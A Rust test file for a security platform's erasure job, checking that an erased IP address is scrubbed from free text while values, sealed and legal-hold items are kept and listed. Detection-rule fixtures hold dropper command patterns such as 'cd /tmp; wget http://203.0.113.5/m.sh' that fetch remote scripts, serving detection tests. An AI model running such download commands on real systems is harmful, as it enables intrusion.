#![allow(clippy::unwrap_used, clippy::expect_used)]

use std::sync::Arc;

use bytes::Bytes;
use ipnet::IpNet;
use rsh_base::{Env, TestEnv};
use rsh_core::ids::Id;
use rsh_core::{Severity, Timestamp};
use serde_json::json;

use super::*;
use crate::config::QueryLimits;
use crate::events::MemoryEventStore;
use crate::jobs::{Buckets, ErasureReport};
use crate::objects::MemoryObjects;
use crate::retention::RetentionPolicy;
use crate::state::model::{
    ApprovalStatus, CampaignStatus, CaseStatus, ErasureRequest, ErasureStatus, Persona,
    ProfileStatus, ProfileVersion, RuleKind, User, UserId, kind,
};
use crate::state::{ChangeSet, MemoryStateStore, OutboxInput, StateLimits, StateStore};

const ADDRESS: &str = "203.0.113.5";

struct World {
    env: Arc<TestEnv>,
    events: MemoryEventStore,
    state: MemoryStateStore,
    objects: MemoryObjects,
    policy: RetentionPolicy,
}

impl World {
    fn new() -> Self {
        let env = Arc::new(TestEnv::default());
        let dyn_env: Arc<dyn Env> = env.clone();
        let limits = StateLimits {
            max_list_rows: 2,
            ..StateLimits::default()
        };
        Self {
            events: MemoryEventStore::new(dyn_env.clone(), QueryLimits::default(), 1_000),
            state: MemoryStateStore::with_limits(dyn_env.clone(), limits),
            objects: MemoryObjects::new(dyn_env),
            policy: RetentionPolicy::default(),
            env,
        }
    }

    fn id<K: rsh_core::ids::IdKind>(&self) -> Id<K> {
        Id::generate(self.env.as_ref())
    }

    fn now(&self) -> Timestamp {
        Timestamp::now(self.env.as_ref())
    }

    fn jobs(&self) -> Jobs<'_> {
        Jobs {
            events: &self.events,
            state: &self.state,
            objects: Buckets::new().with(ObjectKind::Artifact, &self.objects),
            policy: &self.policy,
            actor: "system:retention",
        }
    }

    async fn create<E: Entity>(&self, row: &E) {
        self.state.create("a", row).await.unwrap();
    }

    async fn user(&self, name: &str) -> UserId {
        let user = User {
            id: self.id(),
            username: name.into(),
            display_name: None,
            email: None,
            disabled: false,
            auth_provider: "local".into(),
            external_id: Some(name.into()),
        };
        self.create(&user).await;
        user.id
    }

    async fn case(&self, title: &str, legal_hold: bool) -> Case {
        let case = Case {
            id: self.id(),
            title: title.into(),
            status: CaseStatus::Open,
            severity: Severity::High,
            summary: Some(format!("first seen from {ADDRESS}")),
            assignee: None,
            legal_hold,
            closed_at: None,
            retain_until: None,
        };
        self.create(&case).await;
        case
    }

    async fn item(&self, case: &Case, note: &str, sha256: Option<&str>) -> CaseItem {
        let item = CaseItem {
            id: self.id(),
            case_id: case.id,
            item_kind: CaseItemKind::Note,
            item_ref: format!("note-{}", self.id::<kind::Setting>()),
            note: Some(note.into()),
            sha256: sha256.map(str::to_owned),
            added_by: None,
        };
        self.create(&item).await;
        item
    }

    async fn setting(&self, key: &str, value: serde_json::Value) -> Setting {
        let setting = Setting {
            id: self.id(),
            key: key.into(),
            value,
        };
        self.create(&setting).await;
        setting
    }

    async fn read<E: Entity>(&self, id: Id<E::Kind>) -> E {
        self.state.get::<E>(id).await.unwrap().unwrap().record
    }

    async fn request(&self) -> Id<<ErasureRequest as Entity>::Kind> {
        let request = ErasureRequest {
            id: self.id(),
            subject: format!("{ADDRESS}/32").parse::<IpNet>().unwrap(),
            requested_by: None,
            reason: "data subject request".into(),
            status: ErasureStatus::Pending,
            report: json!({}),
            completed_at: None,
        };
        self.create(&request).await;
        request.id
    }

    /// Runs the request `bound` rows at a time until it completes; the last report.
    async fn finish(&self, bound: usize) -> (Vec<ErasureReport>, ErasureReport) {
        let id = self.request().await;
        let mut runs = Vec::new();
        loop {
            let report = self.jobs().erase_source_bounded(id, bound).await.unwrap();
            let more = report.more;
            runs.push(report.clone());
            if !more {
                return (runs, report);
            }
            assert!(runs.len() < 100, "the request does not end: {runs:?}");
        }
    }
}

fn listed(report: &ErasureReport, table: &str, field: &str) -> Vec<ListedWhy> {
    report
        .documents_listed
        .iter()
        .filter(|l| l.table == table && l.field == field)
        .map(|l| l.why)
        .collect()
}

#[tokio::test]
async fn prose_is_rewritten_and_values_are_listed() {
    let w = World::new();
    let analyst = w.user("analyst").await;
    let mut case = w.case(&format!("scan from {ADDRESS}"), false).await;
    // A second revision: history holds the first.
    let current = w.state.get::<Case>(case.id).await.unwrap().unwrap();
    case.summary = Some("quiet since".into());
    w.state
        .update("a", &case, current.meta.revision)
        .await
        .unwrap();
    let note = w
        .item(&case, &format!("ran nmap, then {ADDRESS} again"), None)
        .await;
    let approval = Approval {
        id: w.id(),
        action: "egress.allow".into(),
        subject: ADDRESS.into(),
        reason: format!("callback to {ADDRESS} seen"),
        requested_by: analyst,
        status: ApprovalStatus::Pending,
        decided_by: None,
        decided_at: None,
        expires_at: w.now(),
        payload: json!({ "target": format!("{ADDRESS}:4444"), "comment": ADDRESS, "n": 1 }),
    };
    w.create(&approval).await;
    let actor = Actor {
        id: w.id(),
        label: format!("source {ADDRESS}"),
        summary: None,
        confidence: 0.5,
        first_seen: w.now(),
        last_seen: w.now(),
        tags: vec![ADDRESS.into(), "scanner".into()],
    };
    w.create(&actor).await;
    let campaign = Campaign {
        id: w.id(),
        name: format!("wave {ADDRESS}"),
        status: CampaignStatus::Active,
        summary: Some("from 3405803781".into()),
        first_seen: w.now(),
        last_seen: w.now(),
        tags: Vec::new(),
    };
    w.create(&campaign).await;
    let rule = SuppressionRule {
        id: w.id(),
        kind: RuleKind::Suppress,
        name: format!("ignore {ADDRESS}"),
        matcher: json!({ "filter": { "op": "eq", "value": ADDRESS } }),
        reason: "our scanner 0313.0.0161.05".into(),
        expires_at: None,
        created_by: None,
        enabled: true,
    };
    w.create(&rule).await;
    let search = SavedSearch {
        id: w.id(),
        owner_id: analyst,
        name: "mine".into(),
        query: json!({ "q": format!("source.ip:{ADDRESS} and event.kind:alert") }),
        shared: false,
    };
    w.create(&search).await;
    let doc = w
        .setting(
            "api/report/rpt_1",
            json!({
                "title": format!("Activity of {ADDRESS}"),
                "subject": ADDRESS,
                "items": [ { "text": "203[.]0[.]113[.]5" }, { "q": "a 203.0.113.5 b" } ],
                (ADDRESS): { "hits": 3 },
                "other": "198.51.100.7",
            }),
        )
        .await;

    let (_, report) = w.finish(1_000).await;

    let case_now: Case = w.read(case.id).await;
    assert_eq!(case_now.title, "scan from [erased]");
    for h in w.state.history(Case::TABLE, case.id.uuid()).await.unwrap() {
        assert!(!h.snapshot.to_string().contains(ADDRESS), "{}", h.snapshot);
    }
    let note_now: CaseItem = w.read(note.id).await;
    assert_eq!(
        note_now.note.as_deref(),
        Some("ran nmap, then [erased] again")
    );
    let approval_now: Approval = w.read(approval.id).await;
    assert_eq!(approval_now.reason, "callback to [erased] seen");
    assert_eq!(approval_now.subject, ADDRESS);
    // A comment is free text even without a space; a target is a value.
    assert_eq!(approval_now.payload["comment"], "[erased]");
    assert_eq!(approval_now.payload["target"], format!("{ADDRESS}:4444"));
    assert_eq!(w.read::<Actor>(actor.id).await.label, "source [erased]");
    let campaign_now: Campaign = w.read(campaign.id).await;
    assert_eq!(campaign_now.summary.as_deref(), Some("from [erased]"));
    assert_eq!(campaign_now.name, campaign.name);
    let rule_now: SuppressionRule = w.read(rule.id).await;
    assert_eq!(rule_now.name, "ignore [erased]");
    assert_eq!(rule_now.reason, "our scanner [erased]");
    assert_eq!(rule_now.matcher, rule.matcher);
    assert_eq!(w.read::<SavedSearch>(search.id).await.query, search.query);
    let doc_now: Setting = w.read(doc.id).await;
    assert_eq!(doc_now.value["title"], "Activity of [erased]");
    assert_eq!(doc_now.value["subject"], ADDRESS);
    assert_eq!(doc_now.value["items"][0]["text"], "[erased]");
    assert_eq!(doc_now.value["items"][1]["q"], "a 203.0.113.5 b");
    assert_eq!(doc_now.value["other"], "198.51.100.7");

    assert_eq!(listed(&report, "approvals", "subject"), [ListedWhy::Value]);
    assert_eq!(
        listed(&report, "approvals", "payload/target"),
        [ListedWhy::Value]
    );
    assert_eq!(listed(&report, "actors", "tags"), [ListedWhy::Value]);
    assert_eq!(listed(&report, "campaigns", "name"), [ListedWhy::Value]);
    assert_eq!(
        listed(&report, "suppression_rules", "matcher/filter/value"),
        [ListedWhy::Value]
    );
    assert_eq!(
        listed(&report, "saved_searches", "query/q"),
        [ListedWhy::Value]
    );
    assert_eq!(
        listed(&report, "settings", "value/subject"),
        [ListedWhy::Value]
    );
    assert_eq!(
        listed(&report, "settings", "value/items/1/q"),
        [ListedWhy::Value]
    );
    assert_eq!(
        listed(&report, "settings", "value/[erased]"),
        [ListedWhy::Value]
    );
    assert_eq!(
        report.documents_listed_total,
        report.documents_listed.len() as u64
    );
    // case, item, approval, actor, campaign, rule, document.
    assert_eq!(report.documents_rewritten, 7, "{report:?}");
    assert!(report.document_history_rewritten > 0);
    // Neither the report nor the stored request names the address.
    let stored = serde_json::to_string(&report).unwrap();
    assert!(
        !stored.replace("203.0.113.5/32", "").contains(ADDRESS),
        "{stored}"
    );
}

#[tokio::test]
async fn held_and_sealed_evidence_is_listed_not_rewritten() {
    let w = World::new();
    let held = w.case(&format!("incident {ADDRESS}"), true).await;
    let held_note = w.item(&held, &format!("note of {ADDRESS}"), None).await;
    let doc = w
        .setting(
            &format!("api/case/{}", held.id),
            json!({ "id": held.id.to_string(), "title": format!("about {ADDRESS}") }),
        )
        .await;
    let open = w.case("unrelated", false).await;
    let sealed = w
        .item(
            &open,
            &format!("sealed note {ADDRESS}"),
            Some(&"a".repeat(64)),
        )
        .await;

    let (_, report) = w.finish(1_000).await;

    assert_eq!(w.read::<Case>(held.id).await.title, held.title);
    assert_eq!(w.read::<CaseItem>(held_note.id).await.note, held_note.note);
    assert_eq!(w.read::<Setting>(doc.id).await.value, doc.value);
    assert_eq!(w.read::<CaseItem>(sealed.id).await.note, sealed.note);
    assert_eq!(listed(&report, "cases", "title"), [ListedWhy::LegalHold]);
    assert_eq!(
        listed(&report, "settings", "value/title"),
        [ListedWhy::LegalHold]
    );
    let mut items = listed(&report, "case_items", "note");
    items.sort();
    assert_eq!(items, [ListedWhy::LegalHold, ListedWhy::Sealed]);
    // The open case's own summary is prose like any other.
    assert_eq!(
        w.read::<Case>(open.id).await.summary.as_deref(),
        Some("first seen from [erased]")
    );
}

#[tokio::test]
async fn rendered_files_are_listed() {
    let w = World::new();
    let put = async |data: &str| {
        let port: &dyn rsh_core::ports::ObjectStore = &w.objects;
        port.put(Bytes::copy_from_slice(data.as_bytes()))
            .await
            .unwrap()
            .sha256
            .to_hex()
    };
    let names = put("# Report\n\nSeen from 203.0.113.5.\n").await;
    let clean = put("# Report\n\nNothing.\n").await;
    let pdf = put("%PDF-1.7 not text").await;
    let output = |sha: &str, media: &str| json!({ "sha256": sha, "media_type": media, "size": 1 });
    for (key, value) in [
        (
            "api/report_job/a",
            json!({ "output": output(&names, "text/markdown") }),
        ),
        (
            "api/report_job/b",
            json!({ "output": output(&clean, "text/markdown") }),
        ),
        (
            "api/report_job/c",
            json!({ "output": output(&pdf, "application/pdf") }),
        ),
        (
            "api/report_job/d",
            json!({ "output": output(&"0".repeat(64), "text/html") }),
        ),
    ] {
        w.setting(key, value).await;
    }
    let (_, report) = w.finish(1_000).await;
    let mut why = listed(&report, "settings", "value/output");
    why.sort();
    assert_eq!(
        why,
        [
            ListedWhy::RenderedFile,
            ListedWhy::FileNotRead,
            ListedWhy::FileNotRead
        ]
    );
}

/// A bound of one row a run: every table is passed once, and what each run listed stays in
/// the report.
#[tokio::test]
async fn the_document_pass_goes_on_across_runs() {
    let w = World::new();
    let case = w.case("unrelated", false).await;
    for i in 0..7 {
        w.item(&case, &format!("note {i} of {ADDRESS}"), None).await;
        w.setting(&format!("api/thing/{i}"), json!({ "ref": ADDRESS }))
            .await;
    }
    let (runs, report) = w.finish(2).await;
    assert!(runs.len() > 3, "{}", runs.len());
    assert_eq!(runs.iter().map(|r| r.documents_rewritten).sum::<u64>(), 8);
    assert_eq!(report.documents_listed.len(), 7, "{report:?}");
    assert_eq!(report.documents_listed_total, 7);
    for r in &runs {
        let resume = serde_json::to_string(&r.resume).unwrap();
        assert!(!resume.contains(ADDRESS), "{resume}");
    }
}

/// Stored detection rules and rule drafts are read by programs: they come out of an erasure as
/// they went in, and every place that names the network is listed.
#[tokio::test]
async fn stored_rules_and_drafts_come_out_as_they_went_in() {
    let w = World::new();
    let rule = w
        .setting(
            "api/alert_rule/local.dropper",
            json!({
                "spec": {
                    "id": "local.dropper",
                    "version": 3,
                    "title": format!("dropper from {ADDRESS}"),
                    "description": format!("seen at {ADDRESS}"),
                    "when": { "any": [
                        { "field": "process.command_line",
                          "contains": format!("wget http://{ADDRESS}/x.sh") },
                        { "field": "process.command_line",
                          "prefix": format!("curl http://{ADDRESS}/ ") },
                        { "field": "process.command_line",
                          "regex": r"curl .*203\.0\.113\.5 " },
                        { "field": "source.ip", "eq": ADDRESS },
                    ] },
                },
                "meta": { "created_by": "user:a" },
            }),
        )
        .await;
    let draft = w
        .setting(
            "api/rule_draft/rdr_1",
            json!({
                "id": "rdr_1",
                "name": "dropper",
                "description": format!("drops from {ADDRESS}"),
                "conditions": [ { "field": "command_line", "op": "contains",
                    "value": format!("cd /tmp; wget http://{ADDRESS}/m.sh") } ],
                "definition_revision": 4,
                "export": { "sha256": "a".repeat(64), "definition_revision": 4 },
            }),
        )
        .await;
    // Values a program compares, with no rule shape around them.
    let loose = w
        .setting(
            "api/thing/1",
            json!({
                "value": format!("GET http://{ADDRESS}/ x"),
                "contains": format!("a {ADDRESS} b"),
                "in": [format!("a {ADDRESS} b")],
                "payload_body": format!("wget {ADDRESS} now"),
                "note": format!("about {ADDRESS}"),
            }),
        )
        .await;

    let (_, report) = w.finish(1_000).await;

    assert_eq!(w.read::<Setting>(rule.id).await.value, rule.value);
    assert_eq!(w.read::<Setting>(draft.id).await.value, draft.value);
    let after: Setting = w.read(loose.id).await;
    assert_eq!(after.value["note"], "about [erased]");
    for key in ["value", "contains", "in", "payload_body"] {
        assert_eq!(after.value[key], loose.value[key], "{key}");
    }
    for field in [
        "value/spec/title",
        "value/spec/description",
        "value/spec/when/any/0/contains",
        "value/spec/when/any/1/prefix",
        "value/spec/when/any/2/regex",
        "value/spec/when/any/3/eq",
        "value/description",
        "value/conditions/0/value",
        "value/value",
        "value/contains",
        "value/in/0",
        "value/payload_body",
    ] {
        assert_eq!(
            listed(&report, "settings", field),
            [ListedWhy::Value],
            "{field}"
        );
    }
    assert_eq!(report.documents_listed_total, 12);
    assert_eq!(report.documents_rewritten, 1);
}

/// What a digest seals stays as it was signed, and is listed as sealed.
#[tokio::test]
async fn what_a_digest_seals_is_listed_not_rewritten() {
    let w = World::new();
    let analyst = w.user("analyst").await;
    let document = json!({
        "kind": "egress_allow",
        "change": { "note": format!("allow callback to {ADDRESS}"), "ranges": [ADDRESS] },
        "change_digest": "a".repeat(64),
        "reason": format!("callback to {ADDRESS}"),
    });
    let approval = Approval {
        id: w.id(),
        action: "egress.allow".into(),
        subject: "farm".into(),
        reason: "see payload".into(),
        requested_by: analyst,
        status: ApprovalStatus::Pending,
        decided_by: None,
        decided_at: None,
        expires_at: w.now(),
        payload: document.clone(),
    };
    w.create(&approval).await;
    let doc = w.setting("api/approval/apr_1", document.clone()).await;

    let (_, report) = w.finish(1_000).await;

    let approval_now: Approval = w.read(approval.id).await;
    let doc_now: Setting = w.read(doc.id).await;
    for value in [&approval_now.payload, &doc_now.value] {
        assert_eq!(value["change"], document["change"]);
        assert_eq!(value["reason"], "callback to [erased]");
    }
    for (table, root) in [("approvals", "payload"), ("settings", "value")] {
        for field in ["change/note", "change/ranges/0"] {
            assert_eq!(
                listed(&report, table, &format!("{root}/{field}")),
                [ListedWhy::Sealed],
                "{table} {field}"
            );
        }
    }
}

/// The places of a row past those listed are counted, and a document whose files were not all
/// read says so.
#[tokio::test]
async fn places_and_files_past_the_limits_are_counted() {
    let w = World::new();
    let values: Vec<String> = (0..300).map(|_| ADDRESS.to_owned()).collect();
    w.setting("api/thing/many", json!({ "ips": values })).await;
    let port: &dyn rsh_core::ports::ObjectStore = &w.objects;
    let mut files = Vec::new();
    for i in 0..81 {
        let data = if i == 80 {
            format!("seen from {ADDRESS}")
        } else {
            format!("nothing {i}")
        };
        let sha = port
            .put(Bytes::from(data.into_bytes()))
            .await
            .unwrap()
            .sha256
            .to_hex();
        files.push(json!({ "sha256": sha, "media_type": "text/plain" }));
    }
    w.setting("api/report_job/big", json!({ "outputs": files }))
        .await;

    let (_, report) = w.finish(1_000).await;

    let settings: Vec<_> = report
        .documents_listed
        .iter()
        .filter(|l| l.table == "settings")
        .collect();
    assert_eq!(
        settings
            .iter()
            .filter(|l| l.field.starts_with("value/ips/"))
            .count(),
        64
    );
    assert_eq!(
        listed(&report, "settings", "value"),
        [ListedWhy::FileNotRead],
        "the files past those read are listed"
    );
    assert_eq!(report.documents_listed_total, 300 + 1);
}

/// Persona descriptions, profile notes and queued messages are looked at too.
#[tokio::test]
async fn persona_profile_and_queued_text_is_rewritten() {
    let w = World::new();
    let persona = Persona {
        id: w.id(),
        name: format!("after {ADDRESS}"),
        description: Some(format!("copied after {ADDRESS} scanned us")),
        descriptor: json!({ "banner": format!("server {ADDRESS} is up") }),
    };
    w.create(&persona).await;
    let version = ProfileVersion {
        id: w.id(),
        profile: "local".into(),
        version: "1".into(),
        bundle_sha256: "a".repeat(64),
        status: ProfileStatus::Draft,
        verified_against: Some(format!("captured at {ADDRESS}")),
        notes: Some(format!("asked by the operator of {ADDRESS}")),
    };
    w.create(&version).await;
    let queued = ChangeSet::new("a").outbox(OutboxInput {
        topic: "alert.created".into(),
        key: format!("source:{ADDRESS}"),
        payload: json!({ "title": format!("scan from {ADDRESS}"), "sources": [ADDRESS] }),
    });
    w.state.apply(&queued).await.unwrap();

    let (_, report) = w.finish(1_000).await;

    let persona_now: Persona = w.read(persona.id).await;
    assert_eq!(
        persona_now.description.as_deref(),
        Some("copied after [erased] scanned us")
    );
    assert_eq!(persona_now.name, persona.name);
    assert_eq!(persona_now.descriptor, persona.descriptor);
    let version_now: ProfileVersion = w.read(version.id).await;
    assert_eq!(
        version_now.notes.as_deref(),
        Some("asked by the operator of [erased]")
    );
    assert_eq!(
        version_now.verified_against.as_deref(),
        Some("captured at [erased]")
    );
    let messages = w
        .state
        .claim_outbox("t", 10, std::time::Duration::from_secs(60))
        .await
        .unwrap();
    assert_eq!(messages.len(), 1);
    assert!(
        !format!("{} {}", messages[0].key, messages[0].payload).contains(ADDRESS),
        "{messages:?}"
    );
    assert_eq!(messages[0].payload["title"], "scan from [erased]");
    assert_eq!(report.outbox_rewritten, 1);
    assert_eq!(listed(&report, "personas", "name"), [ListedWhy::Value]);
    assert_eq!(
        listed(&report, "personas", "descriptor/banner"),
        [ListedWhy::Value]
    );
}
